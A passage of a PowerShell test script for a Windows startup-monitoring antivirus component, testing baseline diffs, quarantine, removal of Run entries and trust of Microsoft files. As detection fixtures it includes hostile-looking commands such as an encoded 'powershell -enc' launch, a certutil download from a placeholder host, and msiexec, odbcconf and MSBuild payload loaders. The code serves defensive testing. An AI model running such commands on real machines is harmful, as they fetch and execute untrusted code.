    $d = $blf.Diff((New-StartupList @($s1, $s2, $t2, $t3, $r1)), $noScopes, (New-FailureList @($dirFail)), [ref]$first)
    $d2 = $blf.Diff((New-StartupList @($s1, $s2, $t1, $t1b, $t2, $t3, $r1)), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: una carpeta de tareas ilegible no avisa' ($d.Count -eq 0 -and $d2.Count -eq 0) "n=$($d.Count)/$($d2.Count)"

    # Lo leido se juzga siempre, aunque su ubicacion tenga un fallo.
    $t1x = New-StartupEntry 'ScheduledTask' 'System' 'Carpeta\T1#x' 'C:\t\malo.exe'
    $d = $blf.Diff((New-StartupList @($s1, $s2, $t2, $t3, $t1x, $r1)), $noScopes, (New-FailureList @($taskFail)), [ref]$first)
    Check 'Arranque: con T1 bloqueada, una tarea nueva T1#x si avisa' ($d.Count -eq 1 -and $d[0].Name -eq 'Carpeta\T1#x') "n=$($d.Count)"
    $s4 = New-StartupEntry 'Service' 'System' 'Svc4' 'C:\s\four.exe'
    $d = $blf.Diff((New-StartupList @($s1, $s2, $s4, $t1, $t1b, $t2, $t3, $t1x, $r1)), $noScopes, (New-FailureList @($svcFail)), [ref]$first)
    Check 'Arranque: un servicio nuevo leido avisa aunque haya fallo de servicios' ($d.Count -eq 1 -and $d[0].Name -eq 'Svc4') "n=$($d.Count)"
    # Limite de tareas: lo alcanzado se juzga y lo no alcanzado se conserva.
    $capFail = [ClamGuard.StartupReadFailure]::new([ClamGuard.StartupLocation]::ScheduledTask, 'System', $null, $true)
    $t4 = New-StartupEntry 'ScheduledTask' 'System' 'T4' 'C:\t\t4.exe'
    $d = $blf.Diff((New-StartupList @($s1, $s2, $s4, $t2, $t4, $r1)), $noScopes, (New-FailureList @($capFail)), [ref]$first)
    Check 'Arranque: con el limite de tareas, una tarea nueva leida avisa' ($d.Count -eq 1 -and $d[0].Name -eq 'T4') "n=$($d.Count)"
    $d = $blf.Diff((New-StartupList @($s1, $s2, $s4, $t1, $t1b, $t2, $t3, $t1x, $t4, $r1)), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: con el limite de tareas, lo no alcanzado se conserva' ($d.Count -eq 0) "n=$($d.Count)"
    $blh = New-Object ClamGuard.StartupBaseline
    $blh.FileExists = $noFile
    $d = $blh.Diff((New-StartupList @($t2, $r1)), $noScopes, (New-FailureList @($capFail)), [ref]$first)
    $d = $blh.Diff((New-StartupList @($t2, $t4, $r1)), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: el limite de tareas en la foto inicial no silencia tareas nuevas' ($d.Count -eq 1 -and $d[0].Name -eq 'T4' -and $blh.Unread.Count -eq 0) "n=$($d.Count)"

    # Fallo durante la foto inicial: al leerse por fin, se incorpora en silencio.
    $blg = New-Object ClamGuard.StartupBaseline
    $blg.FileExists = $noFile
    $d = $blg.Diff((New-StartupList @($t2, $r1)), $noScopes, (New-FailureList @($svcFail)), [ref]$first)
    $d = $blg.Diff((New-StartupList @($t2, $r1)), $noScopes, (New-FailureList @($svcFail)), [ref]$first)
    Check 'Arranque: servicios aun ilegibles tras la foto inicial no avisan' ($d.Count -eq 0) "n=$($d.Count)"
    $blg.Save($blPath)
    $blg = [ClamGuard.StartupBaseline]::Load($blPath)
    $blg.FileExists = $noFile
    Check 'Arranque: la linea base guardada recuerda lo pendiente' ($blg.Unread.Count -eq 1) "n=$($blg.Unread.Count)"
    $d = $blg.Diff((New-StartupList @($s1, $s2, $t2, $r1)), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: servicios ilegibles en la foto inicial se incorporan en silencio' ($d.Count -eq 0 -and $first) "n=$($d.Count) first=$first"
    $s3 = New-StartupEntry 'Service' 'System' 'Svc3' 'C:\s\three.exe'
    $d = $blg.Diff((New-StartupList @($s1, $s2, $s3, $t2, $r1)), $noScopes, (New-FailureList @()), [ref]$first)
    Check 'Arranque: despues, un servicio nuevo si avisa' ($d.Count -eq 1 -and $d[0].Name -eq 'Svc3' -and -not $first) "n=$($d.Count) first=$first"
    $blg.Save($blPath)
    $blg2 = [ClamGuard.StartupBaseline]::Load($blPath)
    Check 'Arranque: lo pendiente ya leido deja de estar pendiente' ($blg2.Unread.Count -eq 0 -and $blg2.Entries.Count -eq 5) "n=$($blg2.Entries.Count) pend=$($blg2.Unread.Count)"

    # Scopes nuevos de la ultima comparacion.
    $sid3 = 'S-1-5-21-1111111111-2222222222-3333333333-1003'
    $u1 = New-StartupEntry 'RunKey' $sid3 'U1' 'C:\u\u1.exe'
    $d = $blg.Diff((New-StartupList @($s1, $s2, $s3, $t2, $r1, $u1)), [ref]$first)
    Check 'Arranque: LastNewScopes dice que SID se incorporo' ($d.Count -eq 0 -and $first -and $blg.LastNewScopes.Count -eq 1 -and $blg.LastNewScopes[0] -eq $sid3) ($blg.LastNewScopes -join ',')
    $d = $blg.Diff((New-StartupList @($s1, $s2, $s3, $t2, $r1, $u1)), [ref]$first)
    Check 'Arranque: LastNewScopes vacio sin scopes nuevos' ($blg.LastNewScopes.Count -eq 0 -and -not $first)
} catch {
    Check 'Arranque: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    Remove-Item $suDir -Recurse -Force -ErrorAction SilentlyContinue
}

# --- Arranque: vigilancia ----------------------------------------------------------------
Section 'Arranque: vigilancia'
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class FakeStartupSource : ClamGuard.IStartupSource
{
    public List<ClamGuard.StartupEntry> Entries = new List<ClamGuard.StartupEntry>();
    public bool Fail;
    public IList<ClamGuard.StartupEntry> Read()
    {
        if (Fail) throw new System.IO.IOException("lectura de prueba fallida");
        return new List<ClamGuard.StartupEntry>(Entries);
    }
}
public static class FakeStartupActions
{
    public static List<string> Scanned = new List<string>();
    public static List<string> Quarantined = new List<string>();
    public static List<string> Removed = new List<string>();
    public static HashSet<string> Infected = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public static HashSet<string> Trusted = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public static HashSet<string> Existing = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public static bool TrustAll;
    public static bool QuarantineInUse;
    public static bool QuarantineFails;
    public static Dictionary<string, string> Signers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
    public static int ScanErrors;
    public static bool RemoveThrows;
    public static void Reset()
    {
        Scanned.Clear(); Quarantined.Clear(); Removed.Clear(); Infected.Clear(); Trusted.Clear(); Existing.Clear();
        TrustAll = false; QuarantineInUse = false; QuarantineFails = false; ScanErrors = 0; RemoveThrows = false;
        Signers.Clear();
    }
    public static ClamGuard.ClamdScanResult Scan(string path)
    {
        Scanned.Add(path);
        if (ScanErrors > 0) { ScanErrors--; return ClamGuard.ClamdScanResult.ErrorResult("motor no disponible"); }
        ClamGuard.ClamdScanResult r = new ClamGuard.ClamdScanResult();
        if (Infected.Contains(path)) { r.Infected = true; r.Signature = "Win.Test.EICAR_HDB-1"; }
        else r.Clean = true;
        return r;
    }
    public static bool IsTrusted(string path) { return TrustAll || Trusted.Contains(path); }
    public static void Quarantine(string path, string signature)
    {
        Quarantined.Add(path);
        if (QuarantineInUse) throw new System.IO.IOException("El archivo esta siendo utilizado por otro proceso (prueba).", unchecked((int)0x80070020));
        if (QuarantineFails) throw new System.IO.IOException("Acceso denegado (prueba).");
    }
    public static bool Remove(ClamGuard.StartupEntry e)
    {
        Removed.Add(e.Name);
        if (RemoveThrows) throw new InvalidOperationException("retirada de prueba fallida");
        return true;
    }
    public static bool Exists(string path) { return Existing.Contains(path); }
    public static string SignerOf(string path) { string s; return Signers.TryGetValue(path, out s) ? s : null; }
}
"@
$svDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-vigilancia-' + [Guid]::NewGuid().ToString('N'))
$testRunKey = 'Software\ClamGuardTest\Run'
try {
    New-Item -ItemType Directory -Path $svDir | Out-Null
    $fa = [FakeStartupActions]
    function New-Monitor([object]$src, [string]$baseline) {
        $m = New-Object ClamGuard.StartupMonitor -ArgumentList @(
            $src,
            [Func[string,ClamGuard.ClamdScanResult]]{ param($p) [FakeStartupActions]::Scan($p) },
            [Func[string,bool]]{ param($p) [FakeStartupActions]::IsTrusted($p) },
            [Action[string,string]]{ param($p, $s) [FakeStartupActions]::Quarantine($p, $s) },
            $baseline)
        $m.FileExists = [Func[string,bool]]{ param($p) [FakeStartupActions]::Exists($p) }
        $m.RemoveEntry = [Func[ClamGuard.StartupEntry,bool]]{ param($e) [FakeStartupActions]::Remove($e) }
        $m.SignerOf = [Func[string,string]]{ param($p) [FakeStartupActions]::SignerOf($p) }
        $m.IsProtectedMicrosoft = [Func[string,bool]]{ param($p) $false }
        return $m
    }
    $eventsFile = Join-Path $env:CLAMGUARD_DATA 'startup-events.json'
    $src = New-Object FakeStartupSource
    $base0 = New-StartupEntry 'RunKey' 'HKLM64' 'Base' 'C:\Program Files\B\b.exe'
    $src.Entries.Add($base0)
    $blPath = Join-Path $svDir 'startup-baseline.json'
    $fa::Reset()
    $m = New-Monitor $src $blPath
    $m.Poll()
    Check 'Vigilancia: la primera ejecucion no genera eventos ni analiza' ($m.LastEvents.Count -eq 0 -and $fa::Scanned.Count -eq 0 -and (Test-Path $blPath)) "n=$($m.LastEvents.Count)"

    # Run nuevo limpio.
    $clean = New-StartupEntry 'RunKey' 'HKLM64' 'Limpio' '"C:\Program Files\L\limpio.exe" --min'
    $src.Entries.Add($clean)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: Run nuevo limpio da un evento Clean' ($ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Clean -and $ev[0].Name -eq 'Limpio' -and $ev[0].Target -eq 'C:\Program Files\L\limpio.exe') "n=$($ev.Count)"
    Check 'Vigilancia: Run limpio sin cuarentena ni retirada' ($fa::Quarantined.Count -eq 0 -and $fa::Removed.Count -eq 0)
    $stored = [ClamGuard.StartupEventStore]::Load()
    Check 'Vigilancia: el evento queda guardado' ($stored.Count -ge 1 -and $stored[$stored.Count - 1].Name -eq 'Limpio' -and $stored[$stored.Count - 1].Id -gt 0) "n=$($stored.Count)"
    $m.Poll()
    Check 'Vigilancia: la misma entrada no vuelve a avisar' ($m.LastEvents.Count -eq 0)

    # Run nuevo infectado.
    $fa::Reset()
    $fa::Infected.Add('C:\Users\Public\malo.exe') | Out-Null
    $bad = New-StartupEntry 'RunKey' 'HKLM64' 'Malo' 'C:\Users\Public\malo.exe /silent'
    $src.Entries.Add($bad)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: Run infectado da un evento Threat' ($ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $ev[0].Signature -eq 'Win.Test.EICAR_HDB-1') "n=$($ev.Count)"
    Check 'Vigilancia: Run infectado va a cuarentena' ($fa::Quarantined.Count -eq 1 -and $fa::Quarantined[0] -eq 'C:\Users\Public\malo.exe')
    Check 'Vigilancia: Run infectado se retira y el evento lo indica' ($fa::Removed.Count -eq 1 -and $fa::Removed[0] -eq 'Malo' -and $ev[0].Removed -and [string]::IsNullOrEmpty($ev[0].Note)) "note=$($ev[0].Note)"
    $src.Entries.Remove($bad) | Out-Null

    # Cuarentena que falla porque el archivo esta en uso.
    $fa::Reset()
    $fa::Infected.Add('C:\Users\Public\enuso.exe') | Out-Null
    $fa::QuarantineInUse = $true
    $busy = New-StartupEntry 'RunKey' 'HKLM64' 'EnUso' 'C:\Users\Public\enuso.exe'
    $src.Entries.Add($busy)
    $m.Poll()
    $ev = $m.LastEvents
    $inUseNote = 'Quitado del inicio; el archivo est' + [char]0x00E1 + ' en uso'
    Check 'Vigilancia: archivo en uso, la retirada se hace igual' ($fa::Removed.Count -eq 1 -and $ev.Count -eq 1 -and $ev[0].Removed) "n=$($ev.Count)"
    Check 'Vigilancia: archivo en uso, la nota lo dice' ($ev.Count -eq 1 -and $ev[0].Note -eq $inUseNote) "note=$($ev[0].Note)"
    $src.Entries.Remove($busy) | Out-Null

    # Cuarentena que falla por otro motivo: nota generica.
    $fa::Reset()
    $fa::Infected.Add('C:\Users\Public\denegado.exe') | Out-Null
    $fa::QuarantineFails = $true
    $denied = New-StartupEntry 'RunKey' 'HKLM64' 'Denegado' 'C:\Users\Public\denegado.exe'
    $src.Entries.Add($denied)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: otro fallo de cuarentena no dice en uso' ($ev.Count -eq 1 -and $ev[0].Removed -and $ev[0].Note -eq [ClamGuard.StartupMonitor]::NoteQuarantineFailed) "note=$($ev[0].Note)"
    $src.Entries.Remove($denied) | Out-Null
    $ioe = New-Object System.IO.IOException('x', [int]-2147024864)
    Check 'Vigilancia: 0x80070020 es violacion de uso compartido' ([ClamGuard.StartupMonitor]::IsSharingViolation((New-Object System.InvalidOperationException('y', $ioe))))
    Check 'Vigilancia: una IOException cualquiera no es uso compartido' (-not [ClamGuard.StartupMonitor]::IsSharingViolation((New-Object System.IO.IOException('z'))))

    # powershell -enc: sospechoso, sin analisis, cuarentena ni retirada.
    $fa::Reset()
    $enc = New-StartupEntry 'RunKey' 'HKLM64' 'Enc' 'powershell.exe -NoP -enc SQBFAFgA'
    $src.Entries.Add($enc)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: powershell -enc es Suspicious' ($ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Suspicious) "n=$($ev.Count)"
    Check 'Vigilancia: Suspicious sin cuarentena ni retirada' ($fa::Quarantined.Count -eq 0 -and $fa::Removed.Count -eq 0)

    # Ejecutable de confianza: sin evento ni analisis.
    $fa::Reset()
    $winExe = Join-Path $env:WINDIR 'System32\SecurityHealthSystray.exe'
    $fa::Trusted.Add($winExe) | Out-Null
    $trusted = New-StartupEntry 'RunKey' 'HKLM64' 'SecurityHealth' ('"' + $winExe + '"')
    $src.Entries.Add($trusted)
    $m.Poll()
    Check 'Vigilancia: ejecutable de confianza sin evento ni analisis' ($m.LastEvents.Count -eq 0 -and $fa::Scanned.Count -eq 0 -and $fa::Removed.Count -eq 0) "n=$($m.LastEvents.Count)"

    # rundll32 de confianza con una DLL infectada.
    $fa::Reset()
    $fa::Trusted.Add('rundll32.exe') | Out-Null
    $fa::Trusted.Add((Join-Path $env:WINDIR 'System32\rundll32.exe')) | Out-Null
    $fa::Infected.Add('C:\Users\Public\carga.dll') | Out-Null
    $rd = New-StartupEntry 'RunKey' 'HKLM64' 'Rundll' 'rundll32.exe C:\Users\Public\carga.dll,Inicio'
    $src.Entries.Add($rd)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: rundll32 con DLL infectada es Threat' ($ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $ev[0].Target -eq 'C:\Users\Public\carga.dll') "n=$($ev.Count) target=$($ev[0].Target)"
    Check 'Vigilancia: rundll32 analiza y aisla la DLL y retira la entrada' ($fa::Scanned -contains 'C:\Users\Public\carga.dll' -and $fa::Quarantined -contains 'C:\Users\Public\carga.dll' -and $fa::Removed -contains 'Rundll')
    $src.Entries.Remove($rd) | Out-Null

    # Carga util de Windows firmada por Microsoft: ni cuarentena ni retirada.
    $fa::Reset()
    $fa::TrustAll = $true
    $sysDll = Join-Path $env:WINDIR 'System32\shell32.dll'
    $fa::Infected.Add($sysDll) | Out-Null
    $rd2 = New-StartupEntry 'RunKey' 'HKLM64' 'Rundll2' ('rundll32.exe "' + $sysDll + '",Control_RunDLL')
    $src.Entries.Add($rd2)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: un archivo de Windows no se aisla ni se retira' ($ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $fa::Quarantined.Count -eq 0 -and $fa::Removed.Count -eq 0 -and -not $ev[0].Removed -and $ev[0].Note -eq [ClamGuard.StartupMonitor]::NoteProtected) "n=$($ev.Count) q=$($fa::Quarantined.Count) note=$($ev[0].Note)"
    $src.Entries.Remove($rd2) | Out-Null

    # Windows Defender: un archivo suyo firmado por Microsoft nunca se aisla ni se retira.
    $fa::Reset()
    $defExe = 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MSASCuiL.exe'
    $fa::Infected.Add($defExe) | Out-Null
    $m.IsProtectedMicrosoft = [Func[string,bool]]{ param($p) $p -like '*\Windows Defender\Platform\*' }
    $def = New-StartupEntry 'RunKey' 'HKLM64' 'SecurityHealthDef' ('"' + $defExe + '"')
    $src.Entries.Add($def)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: Windows Defender no se aisla ni se retira' ($ev.Count -eq 1 -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $fa::Quarantined.Count -eq 0 -and $fa::Removed.Count -eq 0 -and $ev[0].Note -eq [ClamGuard.StartupMonitor]::NoteProtected) "n=$($ev.Count) note=$($ev[0].Note)"
    $m.IsProtectedMicrosoft = [Func[string,bool]]{ param($p) $false }
    $src.Entries.Remove($def) | Out-Null
    $pd = [Environment]::GetFolderPath('CommonApplicationData')
    Check 'Confianza: un archivo inexistente en la carpeta de Defender no es de Microsoft' (-not [ClamGuard.StartupTrust]::IsDefenderMicrosoft((Join-Path $pd 'Microsoft\Windows Defender\Platform\noexiste.exe')))

    # Servicios de svchost: se juzga su ServiceDll.
    $fa::Reset()
    $svch = Join-Path $env:WINDIR 'system32\svchost.exe'
    $fa::Trusted.Add($svch) | Out-Null
    $msDll = Join-Path $env:WINDIR 'System32\wuaueng.dll'
    $fa::Trusted.Add($msDll) | Out-Null
    $fa::Infected.Add('C:\Users\Public\svc.dll') | Out-Null
    $svcBad = New-StartupEntry 'Service' 'System' 'SvcMalo' ($svch + ' -k netsvcs')
    $svcBad.ServiceDll = 'C:\Users\Public\svc.dll'
    $svcOk = New-StartupEntry 'Service' 'System' 'SvcWindows' ($svch + ' -k netsvcs -p')
    $svcOk.ServiceDll = '%SystemRoot%\System32\wuaueng.dll'
    $src.Entries.Add($svcBad); $src.Entries.Add($svcOk)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: svchost con ServiceDll maliciosa es Threat' ($ev.Count -eq 1 -and $ev[0].Name -eq 'SvcMalo' -and $ev[0].Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $ev[0].Target -eq 'C:\Users\Public\svc.dll' -and $fa::Removed -contains 'SvcMalo' -and $ev[0].ServiceDll -eq 'C:\Users\Public\svc.dll') "n=$($ev.Count) target=$($ev[0].Target)"
    Check 'Vigilancia: svchost con ServiceDll de Microsoft no avisa ni se analiza' (-not ($fa::Scanned -contains $msDll) -and -not ($ev | Where-Object { $_.Name -eq 'SvcWindows' }))
    $src.Entries.Remove($svcBad) | Out-Null; $src.Entries.Remove($svcOk) | Out-Null

    # Binarios de Microsoft que ejecutan otra cosa: se juzga la carga util o se avisa como sospechoso.
    $fa::Reset()
    $fa::TrustAll = $true
    $msi = New-StartupEntry 'RunOnceKey' 'HKLM64' 'Msi' 'msiexec.exe /i C:\Users\Public\x.msi /qn'
    $src.Entries.Add($msi)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: msiexec /i analiza el .msi' ($ev.Count -eq 1 -and $ev[0].Target -eq 'C:\Users\Public\x.msi' -and $fa::Scanned -contains 'C:\Users\Public\x.msi') "n=$($ev.Count) target=$($ev[0].Target)"
    $src.Entries.Remove($msi) | Out-Null
    $fa::Reset()
    $fa::Infected.Add('C:\Users\Public\x2.msi') | Out-Null
    $msi2 = New-StartupEntry 'RunOnceKey' 'HKLM64' 'Msi2' 'msiexec /i C:\Users\Public\x2.msi'
    $cu = New-StartupEntry 'RunKey' 'HKLM64' 'Certutil' 'certutil.exe -urlcache -f http://x/y.exe C:\y.exe'
    $src.Entries.Add($msi2); $src.Entries.Add($cu)
    $m.Poll()
    $ev = $m.LastEvents
    $evMsi = $ev | Where-Object { $_.Name -eq 'Msi2' }
    $evCu = $ev | Where-Object { $_.Name -eq 'Certutil' }
    Check 'Vigilancia: msiexec con un .msi infectado es Threat' ($evMsi -ne $null -and $evMsi.Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $fa::Removed -contains 'Msi2')
    Check 'Vigilancia: certutil es Suspicious y no se retira' ($evCu -ne $null -and $evCu.Verdict -eq [ClamGuard.StartupVerdict]::Suspicious -and -not ($fa::Removed -contains 'Certutil'))
    $src.Entries.Remove($msi2) | Out-Null; $src.Entries.Remove($cu) | Out-Null
    $r = [ClamGuard.StartupCommand]::Resolve('msiexec /i https://x/y.msi', $noFile)
    Check 'Arranque: msiexec con URL es solo en linea' ($r.IsLauncher -and $r.InlineOnly)
    $r = [ClamGuard.StartupCommand]::Resolve('C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe C:\Users\Public\p.xml', $noFile)
    Check 'Arranque: MSBuild analiza el proyecto' ($r.IsLauncher -and $r.Payload -eq 'C:\Users\Public\p.xml') "payload=$($r.Payload)"
    $r = [ClamGuard.StartupCommand]::Resolve('odbcconf.exe /a {REGSVR C:\Users\Public\o.dll}', $noFile)
    Check 'Arranque: odbcconf REGSVR analiza la DLL' ($r.IsLauncher -and $r.Payload -eq 'C:\Users\Public\o.dll') "payload=$($r.Payload)"

    # Actualizaciones: misma entrada, otra version en la ruta y el mismo editor.
    $fa::Reset()
    $srcU = New-Object FakeStartupSource
    $blU = Join-Path $svDir 'baseline-updates.json'
    $mU = New-Monitor $srcU $blU
    $paths = @{
        U1 = @('C:\Program Files\Google\Chrome\Application\120.0.6099.71\chrome.exe', 'C:\Program Files\Google\Chrome\Application\121.0.6167.85\chrome.exe', 'Google LLC', 'Google LLC');
        U2 = @('C:\Apps\app-1.2.3\a.exe', 'C:\Apps\app-1.2.4\a.exe', 'Editor A', 'Otro editor');
        U3 = @('C:\Apps\sinfirma-1.0\s.exe', 'C:\Apps\sinfirma-1.1\s.exe', 'Editor S', $null);
        U4 = @('C:\Apps\x\b.exe', 'C:\Apps\y\b.exe', 'Editor B', 'Editor B');
        U5 = @('C:\Apps\inf-1.0\i.exe', 'C:\Apps\inf-1.1\i.exe', 'Editor I', 'Editor I')
    }
    $uEntries = @{}
    foreach ($k in @('U1', 'U2', 'U3', 'U4', 'U5')) {
        $v = $paths[$k]
        $fa::Existing.Add($v[0]) | Out-Null
        $fa::Signers[$v[0]] = $v[2]
        $uEntries[$k] = New-StartupEntry 'RunKey' 'HKLM64' $k ('"' + $v[0] + '" --arranque')
        $srcU.Entries.Add($uEntries[$k])
    }
    $mU.Poll()
    foreach ($k in @('U1', 'U2', 'U3', 'U4', 'U5')) {
        $v = $paths[$k]
        $fa::Existing.Remove($v[0]) | Out-Null
        $fa::Existing.Add($v[1]) | Out-Null
        if ($v[3] -ne $null) { $fa::Signers[$v[1]] = $v[3] }
        $uEntries[$k].Command = '"' + $v[1] + '" --arranque'
    }
    $fa::Infected.Add($paths['U5'][1]) | Out-Null
    $mU.Poll()
    $ev = $mU.LastEvents
    $names = @($ev | ForEach-Object { $_.Name })
    Check 'Actualizacion: Chrome con otra version y el mismo editor no avisa' (-not ($names -contains 'U1') -and $fa::Scanned -contains $paths['U1'][1]) ($names -join ',')
    Check 'Actualizacion: con otro editor avisa' ($names -contains 'U2')
    Check 'Actualizacion: sin firma avisa' ($names -contains 'U3')
    Check 'Actualizacion: un cambio de carpeta que no es de version avisa' ($names -contains 'U4')
    $evU5 = $ev | Where-Object { $_.Name -eq 'U5' }
    Check 'Actualizacion: una actualizacion infectada es Threat' ($evU5 -ne $null -and $evU5.Verdict -eq [ClamGuard.StartupVerdict]::Threat -and $fa::Removed -contains 'U5')
    Check 'Actualizacion: el firmante queda en la linea base' ((Get-Content $blU -Raw) -match 'Google LLC')
    $wv = [ClamGuard.StartupMonitor]::WithoutVersions('C:\A\app-4.5.6\120.0.6099.71\x.exe')
    Check 'Actualizacion: quita los trozos de version de la ruta' ($wv -eq 'c:\a\app-#\#\x.exe') $wv

    # Motor no disponible: se reintenta en el siguiente sondeo.
    $fa::Reset()
    $fa::ScanErrors = 1
    $fa::Existing.Add('C:\Program Files\R\reintento.exe') | Out-Null
    $retry = New-StartupEntry 'RunKey' 'HKLM64' 'Reintento' '"C:\Program Files\R\reintento.exe"'
    $src.Entries.Add($retry)
    $m.Poll()
    $n1 = $m.LastEvents.Count
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: sin motor no avisa y reintenta despues' ($n1 -eq 0 -and $ev.Count -eq 1 -and $ev[0].Name -eq 'Reintento' -and $fa::Scanned.Count -eq 2) "n1=$n1 n2=$($ev.Count) scans=$($fa::Scanned.Count)"

    # Errores: nunca salen de Poll.
    $fa::Reset()
    $fa::Infected.Add('C:\Users\Public\x2.exe') | Out-Null
    $fa::RemoveThrows = $true
    $x2 = New-StartupEntry 'RunKey' 'HKLM64' 'X2' 'C:\Users\Public\x2.exe'
    $src.Entries.Add($x2)
    $threw = $false
    try { $m.Poll() } catch { $threw = $true }
    $ev = $m.LastEvents
    Check 'Vigilancia: una retirada que falla no rompe el sondeo' (-not $threw -and $ev.Count -eq 1 -and -not $ev[0].Removed -and -not [string]::IsNullOrEmpty($ev[0].Note)) "threw=$threw n=$($ev.Count)"
    $src.Fail = $true
    $threw = $false
    try { $m.Poll() } catch { $threw = $true }
    Check 'Vigilancia: una lectura que falla no rompe el sondeo' (-not $threw)
    $src.Fail = $false

    # Permitido por el usuario: ni cuarentena ni retirada.
    $fa::Reset()
    $fa::Infected.Add('C:\Users\Public\permitido.exe') | Out-Null
    $m.IsAllowed = [Func[string,bool]]{ param($p) $p -eq 'C:\Users\Public\permitido.exe' }
    $allowed = New-StartupEntry 'RunKey' 'HKLM64' 'Permitido' 'C:\Users\Public\permitido.exe'
    $src.Entries.Add($allowed)
    $m.Poll()
    $ev = $m.LastEvents
    Check 'Vigilancia: amenaza permitida por el usuario no se retira' ($ev.Count -eq 1 -and -not $ev[0].Removed -and $fa::Quarantined.Count -eq 0 -and $fa::Removed.Count -eq 0) "n=$($ev.Count)"

    # Linea base persistente: un monitor nuevo no repite avisos.
    $fa::Reset()
    $m2 = New-Monitor $src $blPath
    $m2.Poll()
    Check 'Vigilancia: tras reiniciar no se repiten avisos' ($m2.LastEvents.Count -eq 0 -and $fa::Scanned.Count -eq 0) "n=$($m2.LastEvents.Count)"

    # StartupEventStore: Id crecientes, recorte a 200 y MarkRemoved.
    Remove-Item $eventsFile -Force -ErrorAction SilentlyContinue
    $ids = New-Object System.Collections.ArrayList
    for ($i = 1; $i -le 205; $i++) {
        $e = New-Object ClamGuard.StartupEvent
        $e.Name = 'E' + $i
        $e.Verdict = [ClamGuard.StartupVerdict]::Clean
        [ClamGuard.StartupEventStore]::Append($e)
        $ids.Add($e.Id) | Out-Null
    }
    $growing = $true
    for ($i = 1; $i -lt $ids.Count; $i++) { if ($ids[$i] -le $ids[$i - 1]) { $growing = $false } }
    Check 'Eventos del arranque: los Id crecen' $growing
    $all = [ClamGuard.StartupEventStore]::Load()
    Check 'Eventos del arranque: se conservan los ultimos 200' ($all.Count -eq 200 -and $all[0].Name -eq 'E6' -and $all[199].Name -eq 'E205') "n=$($all.Count) first=$($all[0].Name)"
    $target = $all[10].Id
    [ClamGuard.StartupEventStore]::MarkRemoved($target, 'Quitado por el usuario')
    $all = [ClamGuard.StartupEventStore]::Load()
    $hit = $all | Where-Object { $_.Id -eq $target }
    Check 'Eventos del arranque: MarkRemoved marca el evento' ($hit -ne $null -and $hit.Removed -and $hit.Note -eq 'Quitado por el usuario' -and -not $all[11].Removed)
    $e = New-Object ClamGuard.StartupEvent
    $e.Name = 'Siguiente'
    [ClamGuard.StartupEventStore]::Append($e)
    Check 'Eventos del arranque: el Id sigue creciendo tras recortar' ($e.Id -gt $ids[$ids.Count - 1])
    Remove-Item $eventsFile -Force -ErrorAction SilentlyContinue
    Check 'Eventos del arranque: sin archivo, lista vacia' ([ClamGuard.StartupEventStore]::Load().Count -eq 0)

    # StartupRemover: valor Run en una clave de prueba de HKCU.
    $rk = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($testRunKey)
    $rk.SetValue('ClamGuardPrueba', (Join-Path $svDir 'noexiste.exe'))
    $rk.SetValue('Otro', 'C:\x\otro.exe')
    $rk.Close()
    $runEntry = New-StartupEntry 'RunKey' 'S-1-5-21-1-2-3-1001' 'ClamGuardPrueba' ('"' + (Join-Path $svDir 'noexiste.exe') + '"')
    $runEntry.Source = 'HKEY_CURRENT_USER\' + $testRunKey
    $err = $null
    $ok = [ClamGuard.StartupRemover]::Remove($runEntry, [ref]$err)
    $rk = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($testRunKey)
    $left = $rk.GetValue('ClamGuardPrueba')
    $other = $rk.GetValue('Otro')
    $rk.Close()
    Check 'Retirada: borra el valor Run de prueba' ($ok -and $left -eq $null -and $other -eq 'C:\x\otro.exe') "err=$err"
    $ok = [ClamGuard.StartupRemover]::Remove($runEntry, [ref]$err)
    Check 'Retirada: un valor que ya no esta cuenta como retirado' $ok "err=$err"

    # Nunca algo firmado por Microsoft bajo Windows sin lanzador.
    $rk = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($testRunKey)
    $rk.SetValue('Windows', ('"' + $winExe + '"'))
    $rk.Close()
    $msEntry = New-StartupEntry 'RunKey' 'S-1-5-21-1-2-3-1001' 'Windows' ('"' + $winExe + '"')
    $msEntry.Source = 'HKEY_CURRENT_USER\' + $testRunKey
    $prevTrust = [ClamGuard.StartupRemover]::IsTrustedMicrosoft
    [ClamGuard.StartupRemover]::IsTrustedMicrosoft = [Func[string,bool]]{ param($p) $true }
    try {
        $err = $null
